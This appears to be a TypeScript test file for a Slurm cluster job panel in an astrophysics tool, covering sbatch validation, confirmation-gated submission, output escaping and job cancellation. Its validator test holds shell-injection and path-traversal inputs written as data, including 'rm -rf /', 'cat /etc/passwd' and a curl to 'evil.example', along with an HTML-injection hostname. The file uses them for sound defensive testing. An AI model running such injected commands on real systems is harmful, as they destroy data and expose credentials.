import assert from 'node:assert/strict';
import { readFileSync } from 'node:fs';
import { resolve } from 'node:path';
import { describe, it } from 'node:test';
import { withDom } from '../../test/domHarness';
import { AGENT_DASHBOARD_TABS } from '../AgentDashboardModal';
import {
  ClusterWorkbenchPanel,
  SLURM_TOOLKIT_PRESETS,
  buildSbatchPreviewPayload,
  buildSbatchSubmitPayload,
  checkPartitionTimelimitWarning,
  createDefaultSbatchDraft,
  extractSlurmDagNodes,
  formatDagSlurmResources,
  formatRamGb,
  parseModulesInput,
  validateSbatchFormDraft,
  type ClusterStatusResponse,
  type JobLogsResponse,
  type SbatchPreviewResponse,
  type SbatchSubmitResponse,
} from '../ClusterWorkbenchPanel';

const readSrc = (rel: string) => readFileSync(resolve(process.cwd(), 'src', rel), 'utf8');

describe('ClusterWorkbenchPanel (Phase A4 HPC / Slurm Orchestrator)', () => {
  it('defines presets for all 9 heavy astrophysics toolkits and custom_python', () => {
    const ids = SLURM_TOOLKIT_PRESETS.map((p) => p.id);
    assert.deepEqual(ids, [
      'yt',
      'cloudy',
      'rascas',
      'powderday',
      'prospector',
      'voigtfit',
      'agama',
      'trident',
      'custom_python',
    ]);
  });

  it('validates sbatch form drafts and rejects shell injection and path traversal', () => {
    const valid = createDefaultSbatchDraft('rascas');
    assert.equal(validateSbatchFormDraft(valid), null);

    assert.ok(validateSbatchFormDraft({ ...valid, partition: 'public; rm -rf /' }));
    assert.ok(validateSbatchFormDraft({ ...valid, jobName: 'bad$(whoami)' }));
    assert.ok(validateSbatchFormDraft({ ...valid, outputDir: '../../etc' }));
    assert.ok(validateSbatchFormDraft({ ...valid, inputPath: 'snap | cat /etc/passwd' }));
    assert.ok(validateSbatchFormDraft({ ...valid, walltime: '99:99:99' }));
    assert.ok(validateSbatchFormDraft({ ...valid, cpusPerTask: 0 }));
    assert.ok(validateSbatchFormDraft({ ...valid, memGb: 99999 }));

    const custom = createDefaultSbatchDraft('custom_python');
    assert.equal(validateSbatchFormDraft(custom), null);
    assert.ok(validateSbatchFormDraft({ ...custom, pythonCommand: '' }));
    assert.ok(
      validateSbatchFormDraft({ ...custom, pythonCommand: 'run.py && curl http://evil.example' }),
    );
  });

  it('builds preview and confirmation-gated submit payloads cleanly', () => {
    const draft = createDefaultSbatchDraft('powderday');
    draft.partition = 'gpu';
    draft.gpus = 2;
    draft.gpuType = 'a100';

    const preview = buildSbatchPreviewPayload(draft);
    assert.equal(preview.toolkit, 'powderday');
    assert.equal(preview.partition, 'gpu');
    assert.equal(preview.gpus, 2);
    assert.equal(preview.gpu_type, 'a100');
    assert.equal(preview.input_path, 'parameters_master.py');

    const unconfirmed = buildSbatchSubmitPayload(draft, false);
    assert.equal(unconfirmed.confirm, false);
    const confirmed = buildSbatchSubmitPayload(draft, true);
    assert.equal(confirmed.confirm, true);
  });

  it('formats host RAM values cleanly', () => {
    assert.equal(formatRamGb(0), '0 GB');
    assert.equal(formatRamGb(4096), '4.0 GB');
    assert.equal(formatRamGb(512 * 1024), '512 GB');
  });

  it('mounted panel: no dot or bullet separators, no title=, data-tooltip on controls, 24+ partitions, cancel and recent jobs, no localStorage', async () => {
    await withDom(async ({ document }) => {
      const storageCalls: string[] = [];
      const ls = globalThis.localStorage;
      const origGet = ls.getItem.bind(ls);
      const origSet = ls.setItem.bind(ls);
      ls.getItem = (k: string) => (storageCalls.push(k), origGet(k));
      ls.setItem = (k: string, v: string) => (storageCalls.push(k), origSet(k, v));
      const partitions = Array.from({ length: 24 }, (_, i) => ({
        name: `part${i}`,
        availability: 'up',
        timelimit: '4:00:00',
        nodes: 4,
        state: 'idle',
        cpus_per_node: '64',
        memory_mb: '256000',
        gres: 'none',
      }));
      const fetchImpl: typeof fetch = async () =>
        new Response(
          JSON.stringify({
            slurm_available: true,
            binaries: { squeue: true, sinfo: true, sacct: true, sbatch: true, scancel: true },
            hostname: 'compute01<img src=x data-xss=host>',
            cpu_cores: 32,
            ram_total_mb: 320000,
            ram_available_mb: 250000,
            workspace_jobs_dir: '/tmp/slurm_jobs',
            partitions,
            active_jobs: [
              { job_id: '420001', name: 'yt', partition: 'part0', state: 'RUNNING', elapsed: '0:10', timelimit: '1:00:00', nodes: 1, cpus: 4, nodelist_or_reason: 'n1', log_available: true },
              { job_id: '420002', name: 'cloudy', partition: 'part1', state: 'PENDING', elapsed: '0:00', timelimit: '1:00:00', nodes: 1, cpus: 4, nodelist_or_reason: 'Priority', log_available: false },
            ],
            recent_jobs: [
              { job_id: '419900', name: 'old', partition: 'part0', state: 'COMPLETED', exit_code: '0:0', elapsed: '00:12:00', log_available: true },
            ],
            warnings: [],
          }),
          { status: 200 },
        );
      const panel = new ClusterWorkbenchPanel({ apiBase: 'http://127.0.0.1:8765', fetchImpl });
      const host = document.createElement('div');
      document.body.appendChild(host);
      try {
        panel.mount(host);
        await panel.refreshStatus();
        const text = host.textContent ?? '';
        assert.ok(!text.includes('\u00b7'), 'must not contain middle dot separators');
        assert.ok(!text.includes('\u2022'), 'must not contain bullet separators');
        assert.equal(host.querySelectorAll('[title]').length, 0, 'must not use raw title= attributes');
        const tipped = host.querySelectorAll('button[data-tooltip]');
        assert.ok(tipped.length > 0, 'controls use the unified data-tooltip attribute');
        for (const b of host.querySelectorAll('button[disabled]')) {
          assert.ok(b.getAttribute('data-tooltip') || b.textContent?.trim(), 'disabled control is still labelled');
        }
        assert.equal(host.querySelectorAll('[data-cluster-cancel-job]').length, 2, 'Cancel button for each active job');
        assert.ok(host.querySelector('[data-cluster-recent-jobs]'), 'sacct recent jobs table renders');
        assert.equal(host.querySelectorAll('img[data-xss]').length, 0, 'dynamic text is escaped, not parsed as HTML');
        assert.ok(text.includes('<img src=x data-xss=host>'), 'hostile hostname shown as literal text');
        for (const p of partitions) assert.ok(text.includes(p.name), `partition ${p.name} listed (no 20-row slice)`);
        assert.deepEqual(storageCalls, [], 'must not touch localStorage');
      } finally {
        panel.destroy();
      }
    });
  });

  it('is registered as the cluster tab of AgentDashboardModal', () => {
    assert.ok(AGENT_DASHBOARD_TABS.some((t) => t.id === 'cluster'), 'AgentDashboardModal must register cluster tab');
    // residual source check: constructing the whole modal needs the agent runtime, not mountable here
    assert.ok(readSrc('components/AgentDashboardModal.ts').includes('new ClusterWorkbenchPanel('));
  });

  it('handles cluster status, preview, confirmation-gated submit, and log tail via fetchImpl', async () => {
    const calls: Array<{ url: string; method: string; body?: string }> = [];
    const mockStatus: ClusterStatusResponse = {
      slurm_available: true,
      binaries: { squeue: true, sinfo: true, sacct: true, sbatch: true },
      hostname: 'sc060',
      cpu_cores: 16,
      ram_total_mb: 65536,
      ram_available_mb: 49152,
      workspace_jobs_dir: '/tmp/slurm_jobs',
      partitions: [
        {
          name: 'public',
          availability: 'up',
          timelimit: '7-00:00:00',
          nodes: 60,
          state: 'mix',
          cpus_per_node: '128',
          memory_mb: '515558',
          gres: 'none',
        },
      ],
      active_jobs: [],
      warnings: [],
    };
    const mockPreview: SbatchPreviewResponse = {
      toolkit: 'yt',
      job_name: 'halosight_yt',
      partition: 'public',
      nodes: 1,
      cpus_per_task: 16,
      mem_gb: 64,
      gpus: 0,
      walltime: '02:00:00',
      output_dir: '/tmp/slurm_jobs',
      script_filename: 'halosight_yt.sbatch',
      script: '#!/usr/bin/env bash\n#SBATCH --job-name=halosight_yt\n',
      estimated_command: "python3 -m yt stats 'snapshot_099.hdf5'",
      warnings: [],
    };
    const mockSubmit: SbatchSubmitResponse = {
      job_id: '501234',
      job_name: 'halosight_yt',
      toolkit: 'yt',
      script_path: '/tmp/slurm_jobs/halosight_yt.sbatch',
      log_path: '/tmp/slurm_jobs/halosight-halosight_yt-501234.out',
      err_path: '/tmp/slurm_jobs/halosight-halosight_yt-501234.err',
      script: mockPreview.script,
    };
    const mockLogs: JobLogsResponse = {
      job_id: '501234',
      stdout_path: mockSubmit.log_path,
      stderr_path: mockSubmit.err_path,
      stdout: '[HaloSight] Completed job\n',
      stderr: '',
      stdout_truncated: false,
      stderr_truncated: false,
      tail_lines: 200,
    };

    const fetchImpl: typeof fetch = async (input, init) => {
      const url = String(input);
      const method = init?.method ?? 'GET';
      const body = typeof init?.body === 'string' ? init.body : undefined;
      calls.push({ url, method, body });
      let payload: unknown = {};
      if (url.endsWith('/api/cluster/status')) payload = mockStatus;
      else if (url.endsWith('/api/cluster/sbatch/preview')) payload = mockPreview;
      else if (url.endsWith('/api/cluster/sbatch/submit')) payload = mockSubmit;
      else if (url.includes('/api/cluster/jobs/501234/logs')) payload = mockLogs;
      return new Response(JSON.stringify(payload), {
        status: 200,
        headers: { 'Content-Type': 'application/json' },
      });
    };

    let reportedJobs = -1;
    const panel = new ClusterWorkbenchPanel({
      apiBase: 'http://127.0.0.1:8765',
      fetchImpl,
      onJobCountChange: (c) => {
        reportedJobs = c;
      },
    });

    await panel.refreshStatus();
    assert.equal(reportedJobs, 0);
    assert.equal(panel.getActiveJobCount(), 0);
    assert.equal(panel.hasCurrentPreview(), false);

    // Submit without a generated preview must be blocked even if confirmChecked is set
    const beforeNoPreview = calls.length;
    (panel as unknown as { confirmChecked: boolean }).confirmChecked = true;
    await panel.submitBatchJob();
    assert.equal(calls.length, beforeNoPreview);

    await panel.requestPreview();
    assert.equal(panel.hasCurrentPreview(), true);
    assert.ok(calls.some((c) => c.url.endsWith('/api/cluster/sbatch/preview') && c.method === 'POST'));

    // Mutating the draft after preview invalidates preview and blocks submit until regenerated
    (panel as unknown as { draft: { memGb: number } }).draft.memGb = 128;
    assert.equal(panel.hasCurrentPreview(), false);
    const beforeStale = calls.length;
    (panel as unknown as { confirmChecked: boolean }).confirmChecked = true;
    await panel.submitBatchJob();
    assert.equal(calls.length, beforeStale);

    // Regenerate preview for updated draft, verify unconfirmed submit is still blocked
    await panel.requestPreview();
    assert.equal(panel.hasCurrentPreview(), true);
    const beforeBlocked = calls.length;
    await panel.submitBatchJob();
    assert.equal(calls.length, beforeBlocked);

    // Explicit confirmation enables POST with confirm: true
    (panel as unknown as { confirmChecked: boolean }).confirmChecked = true;
    await panel.submitBatchJob();
    const submitCall = calls.find((c) => c.url.endsWith('/api/cluster/sbatch/submit'));
    assert.ok(submitCall, 'submit POST should be issued once confirmed');
    assert.equal(JSON.parse(submitCall.body ?? '{}').confirm, true);

    await panel.loadJobLogs('501234');
    assert.ok(calls.some((c) => c.url.includes('/api/cluster/jobs/501234/logs')));
    panel.destroy();
  });

  it('extracts and formats Phase C4 Slurm-targeted Astro-Orca DAG nodes with sbatch preview', async () => {
    const dags = [
      {
        id: 'dag-0009',
        name: 'JWST High-z SED Pipeline',
        nodes: [
          {
            id: 'msaexp',
            label: 'msaexp Extraction',
            tool: 'msaexp',
            status: 'completed',
            execution_target: 'local',
          },
          {
            id: 'prospector-posterior',
            label: 'Prospector Posterior',
            tool: 'prospector',
            status: 'pending_approval',
            execution_target: 'slurm',
            slurm_status: 'preview_ready',
            slurm_job_id: null,
            slurm_spec: {
              partition: 'public',
              cpus: 16,
              mem_gb: 48,
              gpus: 0,
              walltime: '08:00:00',
              toolkit: 'prospector',
              nodes: 1,
            },
            output_artifact: {
              payload: {
                script: '#!/usr/bin/env bash\n#SBATCH --partition=public\n',
              },
            },
          },
        ],
      },
    ];

    const extracted = extractSlurmDagNodes(dags);
    assert.equal(extracted.length, 1);
    assert.equal(extracted[0].nodeId, 'prospector-posterior');
    assert.equal(extracted[0].slurmStatus, 'preview_ready');
    assert.ok(extracted[0].sbatchPreview?.includes('#SBATCH --partition=public'));
    assert.equal(
      formatDagSlurmResources(extracted[0].slurmSpec),
      'partition public, 1N, 16 CPUs, 48 GB, 08:00:00',
    );

    const fetchImpl: typeof fetch = async (input) => {
      const url = String(input);
      if (url.endsWith('/api/cluster/status')) {
        return new Response(
          JSON.stringify({
            slurm_available: false,
            binaries: { squeue: false, sinfo: false, sacct: false, sbatch: false },
            hostname: 'workstation',
            cpu_cores: 8,
            ram_total_mb: 32768,
            ram_available_mb: 16384,
            workspace_jobs_dir: '/tmp/slurm_jobs',
            partitions: [],
            active_jobs: [],
            warnings: [],
          }),
          { status: 200 },
        );
      }
      if (url.endsWith('/api/orchestrator/dags')) {
        return new Response(JSON.stringify({ dags }), { status: 200 });
      }
      return new Response(JSON.stringify({}), { status: 200 });
    };

    const panel = new ClusterWorkbenchPanel({
      apiBase: 'http://127.0.0.1:8790',
      fetchImpl,
    });
    await panel.refreshStatus();
    assert.equal(panel.getSlurmDagNodes().length, 1);
    assert.equal(panel.getSlurmDagNodes()[0].dagId, 'dag-0009');
    panel.destroy();
  });

  it('validates Wave-74E Sol fields (qos, workingDir, modules, condaEnv, gpuType, walltime, partition limit) and cancelJob', async () => {
    const draft = createDefaultSbatchDraft('rascas');
    assert.equal(draft.ntasksPerNode, 4);
    draft.qos = 'debug';
    draft.workingDir = 'rascas_work';
    draft.modules = 'openmpi/4.1.5, mamba/latest';
    draft.condaEnv = 'astro-sol';
    assert.equal(validateSbatchFormDraft(draft), null);

    const payload = buildSbatchPreviewPayload(draft);
    assert.equal(payload.qos, 'debug');
    assert.equal(payload.working_dir, 'rascas_work');
    assert.equal(payload.ntasks_per_node, 4);
    assert.deepEqual(payload.modules, ['openmpi/4.1.5', 'mamba/latest']);
    assert.equal(payload.conda_env, 'astro-sol');
    assert.deepEqual(parseModulesInput('gcc/12  openmpi/4.1.5, hdf5'), ['gcc/12', 'openmpi/4.1.5', 'hdf5']);

    // Backend-aligned validation checks (A52B-11)
    assert.ok(validateSbatchFormDraft({ ...draft, walltime: '00:00:00' }));
    assert.ok(validateSbatchFormDraft({ ...draft, walltime: '15-00:00:00' }));
    assert.ok(validateSbatchFormDraft({ ...draft, walltime: '337:00:00' }));
    assert.ok(validateSbatchFormDraft({ ...draft, gpus: 0, gpuType: 'a100' }));
    assert.ok(validateSbatchFormDraft({ ...draft, outputDir: 'run_%j' }));
    assert.ok(validateSbatchFormDraft({ ...draft, jobName: '-bad' }));
    assert.ok(validateSbatchFormDraft({ ...draft, nodes: Number.NaN }));

    // Partition timelimit warning (A52B-11)
    const warn = checkPartitionTimelimitWarning(
      { ...createDefaultSbatchDraft('prospector'), partition: 'htc', walltime: '08:00:00' },
      [
        {
          name: 'htc',
          is_default: true,
          availability: 'up',
          timelimit: '4:00:00',
          nodes: 32,
          idle_nodes: 16,
          state: 'idle',
          cpus_per_node: '64',
          memory_mb: '256000',
          gres: 'none',
        },
      ],
    );
    assert.ok(warn && warn.includes('htc') && warn.includes('4:00:00'));

    // cancelJob calls POST /api/cluster/jobs/{id}/cancel (A52B-05)
    let cancelledUrl = '';
    const fetchImpl: typeof fetch = async (input, init) => {
      const url = String(input);
      if (url.endsWith('/api/cluster/jobs/420001/cancel') && init?.method === 'POST') {
        cancelledUrl = url;
        return new Response(JSON.stringify({ job_id: '420001', cancelled: true }), { status: 200 });
      }
      return new Response(
        JSON.stringify({
          slurm_available: true,
          binaries: { squeue: true, sinfo: true, sacct: true, sbatch: true, scancel: true },
          hostname: 'compute01',
          cpu_cores: 32,
          ram_total_mb: 320000,
          ram_available_mb: 250000,
          workspace_jobs_dir: '/tmp/slurm_jobs',
          partitions: [
            {
              name: 'htc',
              is_default: true,
              availability: 'up',
              timelimit: '4:00:00',
              nodes: 32,
              idle_nodes: 16,
              state: 'idle',
              cpus_per_node: '64',
              memory_mb: '256000',
              gres: 'none',
            },
          ],
          active_jobs: [],
          recent_jobs: [
            {
              job_id: '419900',
              name: 'cloudy_grid',
              partition: 'htc',
              state: 'COMPLETED',
              exit_code: '0:0',
              elapsed: '00:12:00',
              log_available: true,
            },
          ],
          warnings: [],
        }),
        { status: 200 },
      );
    };
    const panel = new ClusterWorkbenchPanel({
      apiBase: 'http://127.0.0.1:8790',
      fetchImpl,
    });
    await panel.cancelJob('420001');
    assert.ok(cancelledUrl.endsWith('/api/cluster/jobs/420001/cancel'));
    panel.destroy();
  });
});
